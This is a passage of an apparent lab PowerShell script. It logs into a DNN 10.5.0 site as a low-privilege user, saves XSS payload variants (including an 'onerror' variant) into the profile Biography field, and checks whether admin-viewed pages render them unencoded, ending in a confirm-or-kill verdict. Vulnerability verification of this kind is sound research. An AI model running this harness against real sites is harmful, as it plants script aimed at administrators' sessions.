    $userRows = Sql-Query 'SELECT UserID, Username, IsSuperUser FROM Users WHERE Username=@u' @{ '@u' = $LowUser }
    if ($userRows.Count -eq 0) { throw 'low-priv user creation failed (PersonaBar CreateUser API did not create the user; see status/body above)' }
    $lowId = $userRows[0]['UserID']
    Log "low-priv user id=$lowId username=$LowUser isSuperUser=$($userRows[0]['IsSuperUser']) createdViaApi=$created"

    # --- low-priv login + profile-edit page discovery ---
    $stage = 'lowpriv-login'
    $low = Login-User $LowUser $LowPass 'Lab!User2026y'
    if (-not $low) { throw 'low-priv user login failed' }
    $lowSession = $low.Session

    $stage = 'profile-edit-discovery'
    $editUrls = @(
        "$Base/Default.aspx?ctl=Profile&userId=$lowId&pageno=2",
        "$Base/Activity-Feed/My-Profile/ctl/Profile/userId/$lowId/pageno/2",
        "$Base/ctl/Profile/userId/$lowId/pageno/2"
    )
    $editUrl = $null; $bioField = $null
    foreach ($u in $editUrls) {
        $g = Req 'GET' $u $lowSession $null $null $null 120
        $fields = Parse-FormFields $g.Body
        $candidate = Find-BioField $fields
        Log "profile-edit GET $u status=$($g.Status) len=$($g.Body.Length) final=$($g.FinalUrl) fields=$($fields.Count) biographyField=$candidate"
        Log "  editFieldNames=$($fields.Keys -join ' | ')"
        Log "  editPostbackTargets=$((Get-PostBackTargets $g.Body) -join ' | ')"
        Set-Content -Path (Join-Path $OutDir 'profile-edit-discovery.html') -Value $g.Body -Encoding utf8
        if ($candidate) { $editUrl = $u; $bioField = $candidate; break }
    }
    if (-not $editUrl) { throw 'profile edit page with a Biography field not found on any ctl=Profile candidate URL' }
    Log "profile edit URL: $editUrl ; Biography field: $bioField"

    # Victim view routes (admin session): social profile + every registered
    # ViewProfile control (ctl=, with/without User Accounts module placement)
    # + admin EditUser page (edit-mode control, reported separately).
    $viewPages = @()
    $viewPages += @{ Kind = 'view'; Name = 'social-friendly'; Url = "$Base/Activity-Feed/My-Profile/userId/$lowId" }
    if ($myProfileTabId) { $viewPages += @{ Kind = 'view'; Name = 'social-tabid'; Url = "$Base/Default.aspx?tabid=$myProfileTabId&userId=$lowId" } }
    $seenUrls = @{}
    foreach ($r in $ctlRows) {
        if ([string]$r['ControlSrc'] -notmatch 'ViewProfile') { continue }
        $key = [string]$r['ControlKey']
        if (-not $key) { continue }
        $u1 = "$Base/Default.aspx?ctl=$key&userId=$lowId"
        if (-not $seenUrls.ContainsKey($u1)) { $seenUrls[$u1] = $true; $viewPages += @{ Kind = 'view'; Name = "ctl-$key"; Url = $u1 } }
        foreach ($ua in $uaRows) {
            $u2 = "$Base/Default.aspx?tabid=$($ua['TabID'])&ctl=$key&mid=$($ua['ModuleID'])&userId=$lowId"
            if (-not $seenUrls.ContainsKey($u2)) { $seenUrls[$u2] = $true; $viewPages += @{ Kind = 'view'; Name = "ctl-$key-mid"; Url = $u2 } }
        }
    }
    $viewPages += @{ Kind = 'edit'; Name = 'admin-edituser'; Url = "$Base/Default.aspx?ctl=Profile&userId=$lowId&pageno=2" }
    # Module-context EditUser (User Accounts placement): UserModuleBase may
    # honour userId when mid is present, unlike the host-control ctl=Profile
    # route which rendered the admin's OWN profile in run 52871597351.
    foreach ($ua in $uaRows) {
        $viewPages += @{ Kind = 'edit'; Name = "admin-profile-mid-$($ua['ModuleID'])"; Url = "$Base/Default.aspx?tabid=$($ua['TabID'])&ctl=Profile&mid=$($ua['ModuleID'])&userId=$lowId&pageno=2" }
    }
    $viewPages += @{ Kind = 'edit'; Name = 'admin-profile-friendly'; Url = "$Base/Admin/User-Accounts/ctl/Profile/mid/381/userId/$lowId/pageno/2" }
    # Self-view of the View-mode sink (low-priv session): proves whether
    # RenderViewMode emits the payload raw at all. Self-XSS only - reported
    # as latent sink, never as victim confirmation. Other-user ViewProfile
    # requires an encrypted userticket param (ViewProfile.ascx.cs) for which
    # no generator exists in the product source.
    $viewPages += @{ Kind = 'selfview'; Name = 'lowpriv-self-viewprofile'; Url = "$Base/Default.aspx?ctl=ViewProfile" }
    foreach ($vp in $viewPages) { Log "victim page [$($vp.Kind)] $($vp.Name): $($vp.Url)" }

    # --- variant loop: low-priv UI save -> DB stored check -> admin view fetch ---
    $results = @{}
    foreach ($v in $Variants) {
        $stage = "variant-$($v.Label)"
        Log "--- variant $($v.Label) ---"
        $saved = $false; $stored = $null
        # Profile.ascx has its own cmdUpdate; EditUser.ascx also has one. Try
        # Profile cmdUpdate targets first, then any cmdUpdate, re-GETting the
        # form each time (fresh viewstate), until the DB value carries the marker.
        $probe = Req 'GET' $editUrl $lowSession $null $null $null 120
        $allTargets = Get-PostBackTargets $probe.Body
        $updateTargets = @($allTargets | Where-Object { $_ -match 'cmdUpdate' } | Sort-Object { if ($_ -match 'Profile\$Profile\$cmdUpdate') { 0 } elseif ($_ -match 'Profile') { 1 } else { 2 } })
        Log "all postback targets: $($allTargets -join ' | ')"
        Log "cmdUpdate postback targets: $($updateTargets -join ' | ')"
        if ($updateTargets.Count -eq 0) {
            $updateTargets = @($allTargets | Where-Object { $_ -match '(?i)update|save' })
            Log "cmdUpdate fallback (update/save targets): $($updateTargets -join ' | ')"
        }
        if ($updateTargets.Count -eq 0) { $updateTargets = @($null) }
        foreach ($target in $updateTargets) {
            if ($saved) { break }
            $g = Req 'GET' $editUrl $lowSession $null $null $null 120
            $fields = Parse-FormFields $g.Body
            $field = Find-BioField $fields
            if (-not $field) { Log '  Biography field disappeared on re-GET'; break }
            $fields[$field] = $v.Value
            if ($target) { $fields['__EVENTTARGET'] = $target; $fields['__EVENTARGUMENT'] = '' }
            $action = Get-FormAction $g.Body $(if ($g.FinalUrl) { $g.FinalUrl } else { $editUrl })
            $p = Req 'POST' $action $lowSession $fields $null 'application/x-www-form-urlencoded' 180
            Start-Sleep -Seconds 2
            $stored = Get-StoredBiography $lowId $bioDefId
            Log "  save POST target=$target status=$($p.Status) len=$($p.Body.Length) final=$($p.FinalUrl) stored=[$stored]"
            if ($stored -and $stored.Contains($v.Marker)) { $saved = $true }
        }
        Log "variant $($v.Label): uiSaveReachedDb=$saved storedExact=$($stored -eq $v.Value) stored=[$stored]"

        $pageResults = @()
        foreach ($vp in $viewPages) {
            $sess = if ($vp.Kind -eq 'selfview') { $lowSession } else { $adminSession }
            $r = Req 'GET' $vp.Url $sess $null $null $null 120
            $exact = $r.Body.Contains($v.Value)
            $markerPresent = $r.Body.Contains($v.Marker)
            $encodedPresent = $r.Body.Contains('&lt;details') -or $r.Body.Contains('&lt;img')
            Log "  victim [$($vp.Kind)] $($vp.Name) status=$($r.Status) len=$($r.Body.Length) exactPayload=$exact marker=$markerPresent encodedTag=$encodedPresent final=$($r.FinalUrl)"
            if ($markerPresent) { Log "    context: $(Snippet $r.Body $v.Marker 110)" }
            $safeName = ($vp.Name -replace '[^A-Za-z0-9-]', '_')
            Set-Content -Path (Join-Path $OutDir "sink-$($v.Label)-$safeName.html") -Value $r.Body -Encoding utf8
            $pageResults += @{ Kind = $vp.Kind; Name = $vp.Name; Url = $vp.Url; Status = $r.Status; Exact = $exact; Marker = $markerPresent; Encoded = $encodedPresent }
        }
        $results[$v.Label] = @{ Saved = $saved; Stored = $stored; StoredExact = ($stored -eq $v.Value); Pages = $pageResults }
    }

    # --- verdict ---
    $stage = 'verdict'
    $plain = $results['plain']; $space = $results['space']; $onerr = $results['onerror']; $pos = $results['positive']
    $plainOnView = @($plain.Pages | Where-Object { $_.Kind -eq 'view' -and $_.Marker }).Count -gt 0
    $posRawPages = @($pos.Pages | Where-Object { $_.Kind -eq 'view' -and $_.Exact })
    $spaceRaw = @($space.Pages | Where-Object { $_.Kind -eq 'view' -and $_.Exact }).Count -gt 0
    $onerrRaw = @($onerr.Pages | Where-Object { $_.Kind -eq 'view' -and $_.Exact }).Count -gt 0
    $posSelfRaw = @($pos.Pages | Where-Object { $_.Kind -eq 'selfview' -and $_.Exact }).Count -gt 0
    $plainSelfMarker = @($plain.Pages | Where-Object { $_.Kind -eq 'selfview' -and $_.Marker }).Count -gt 0
    $posEditMarker = @($pos.Pages | Where-Object { $_.Kind -eq 'edit' -and $_.Marker } | ForEach-Object { $_.Name }) -join ','
    Log "summary: plainMarkerOnViewPage=$plainOnView positiveStoredExact=$($pos.StoredExact) positiveRawViewPages=$(($posRawPages | ForEach-Object { $_.Name }) -join ',') spaceRawOnView=$spaceRaw onerrorRawOnView=$onerrRaw plainSelfViewMarker=$plainSelfMarker positiveSelfViewRaw=$posSelfRaw positiveEditMarkerPages=$posEditMarker"

    if ($posRawPages.Count -gt 0) {
        $verdict = 'SINK-CONFIRMED'
        $reason = "Low-priv UI-saved Biography payload rendered EXACT and unencoded in admin-fetched view page(s): $(($posRawPages | ForEach-Object { $_.Name + ' ' + $_.Url }) -join '; '). Stored value after UI save exact=$($pos.StoredExact). Controls: plain marker on view=$plainOnView, space-variant raw=$spaceRaw, onerror-variant raw=$onerrRaw (both expected False)."
    } elseif (-not $pos.Saved) {
        $verdict = 'BLOCKED'
        $reason = "Positive payload never reached the DB through the low-priv profile-edit UI postback (stored=[$($pos.Stored)]), so the sink was not exercised. Plain saved=$($plain.Saved), space saved=$($space.Saved), onerror saved=$($onerr.Saved) - see cmdUpdate target diagnostics above."
    } elseif (-not $pos.StoredExact) {
        $verdict = 'SINK-DEAD'
        $reason = "Save-side InputFilter stripped/altered the positive payload before storage (stored=[$($pos.Stored)]), and no admin view page contained it unencoded. Filter bypass does not survive the real UI save route on 10.5.0."
    } elseif (-not $plainOnView) {
        $verdict = 'BLOCKED'
        $reason = "Positive payload stored exact through UI save, but the plain-text marker never appeared on any admin view page, so no profile-view render route was proven reachable - cannot confirm or kill. Registered ViewProfile controls and fetched URLs are logged above; page captures in out\sink-*.html."
    } else {
        $verdict = 'SINK-DEAD'
        $reason = "Positive payload stored exact through low-priv UI save (save filter survived) and the plain marker renders on an admin view page (render route proven), but the payload never appears unencoded on any admin view page (social page: JS-escaped KO observable + text: binding; ctl ViewProfile/EditUser render the viewer's own profile; other-user ViewProfile needs encrypted userticket with no in-product generator). Space raw=$spaceRaw, onerror raw=$onerrRaw, selfViewRaw=$posSelfRaw (latent RenderViewMode sink, self only), editMarkerPages=$posEditMarker. No reachable victim raw sink on default 10.5.0 routes tested."
    }
} catch {
    $verdict = 'BLOCKED'
    $reason = "stage=$stage : $($_.Exception.Message)"
    Log "EXCEPTION stage=$stage : $($_.Exception.Message)"
}
Log "VERDICT: $verdict"
Log "REASON: $reason"
